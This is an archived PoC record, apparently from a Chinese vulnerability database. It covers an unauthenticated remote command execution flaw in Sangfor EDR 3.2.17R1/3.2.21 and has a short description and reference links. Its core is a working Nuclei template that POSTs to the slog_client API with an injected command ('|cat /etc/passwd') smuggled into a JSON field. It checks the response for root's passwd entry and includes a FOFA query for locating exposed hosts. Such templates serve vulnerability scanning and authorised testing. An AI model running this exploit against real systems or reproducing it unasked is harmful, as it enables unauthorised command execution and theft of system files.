---
title: 'sangfor-edr-rce: Sangfor EDR 3.2.17R1/3.2.21 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: 深信服
product: Sangfor EDR
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/sangfor/sangfor-edr-rce.yaml
biupoc_url: https://poc.biu.life/ti/sKofPBprLmw89pbxvEXAjH-lvUB_lRcUZjeeYWjDWsRcT2NEMmQNlwMgO5W49b5MXorp6vcQiBwxGrxZY8AJrYf95-bvnG3iVmwlxBOV4BysPitvkw
references:
- https://beaglesecurity.com/blog/vulnerability/sangfor-edr-3-2-17R1-3-2-21-rce.html
- https://github.com/emadshanab/goby-poc/blob/main/Sangfor-EDR-3.2.21-Arbitrary-code-execution-vulnerability.json
- https://www.sentinelone.com/vulnerability-database/cve-2025-34041/
- https://www.sangfor.com/blog/cybersecurity/sangfor-endpoint-secure-remote-command-execution-vulnerability
- https://nvd.nist.gov/vuln/detail/CVE-2025-34041
- https://s4e.io/tools/sangfor-edr-remote-code-execution
- https://nsfocusglobal.com/sangfor-edr-remote-command-execution-vulnerability-handling-guide/
---

# sangfor-edr-rce: Sangfor EDR 3.2.17R1/3.2.21 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sKofPBprLmw89pbxvEXAjH-lvUB_lRcUZjeeYWjDWsRcT2NEMmQNlwMgO5W49b5MXorp6vcQiBwxGrxZY8AJrYf95-bvnG3iVmwlxBOV4BysPitvkw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Sangfor EDR
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Sangfor EDR 3.2.17R1/3.2.21 allows remote unauthenticated users to to execute arbitrary commands.

## PoC

```yaml
id: sangfor-edr-rce

info:
  name: Sangfor EDR 3.2.17R1/3.2.21 - Remote Code Execution
  author: pikpikcu
  severity: critical
  description: Sangfor EDR 3.2.17R1/3.2.21 allows remote unauthenticated users to to execute arbitrary commands.
  reference:
    - https://www.cnblogs.com/0day-li/p/13650452.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-78
  metadata:
    max-request: 1
    fofa-query: app="sangfor"
  tags: rce,sangfor,vuln

http:
  - method: POST
    path:
      - "{{BaseURL}}/api/edr/sangforinter/v2/cssp/slog_client?token=eyJtZDUiOnRydWV9"

    headers:
      Content-Type: application/x-www-form-urlencoded

    body: |
      {"params":"w=123\"'1234123'\"|cat /etc/passwd"}

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100d5095c7e8726c1caf25168067fdf7e4827a08d26e6487e9f934074f95f2316b7022100877f0f597654d5c219e3669352156976866823f137c8a21f91ceef64663702c6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sangfor-edr-rce-sangfor-edr-3-2-17r1-3-2-21-remote-code-execution.yaml`](../../pocs/2025/2025_sangfor-edr-rce-sangfor-edr-3-2-17r1-3-2-21-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/sangfor/sangfor-edr-rce.yaml
- https://beaglesecurity.com/blog/vulnerability/sangfor-edr-3-2-17R1-3-2-21-rce.html
- https://github.com/emadshanab/goby-poc/blob/main/Sangfor-EDR-3.2.21-Arbitrary-code-execution-vulnerability.json
- https://www.sentinelone.com/vulnerability-database/cve-2025-34041/
- https://www.sangfor.com/blog/cybersecurity/sangfor-endpoint-secure-remote-command-execution-vulnerability
- https://nvd.nist.gov/vuln/detail/CVE-2025-34041
- https://s4e.io/tools/sangfor-edr-remote-code-execution
- https://nsfocusglobal.com/sangfor-edr-remote-command-execution-vulnerability-handling-guide/
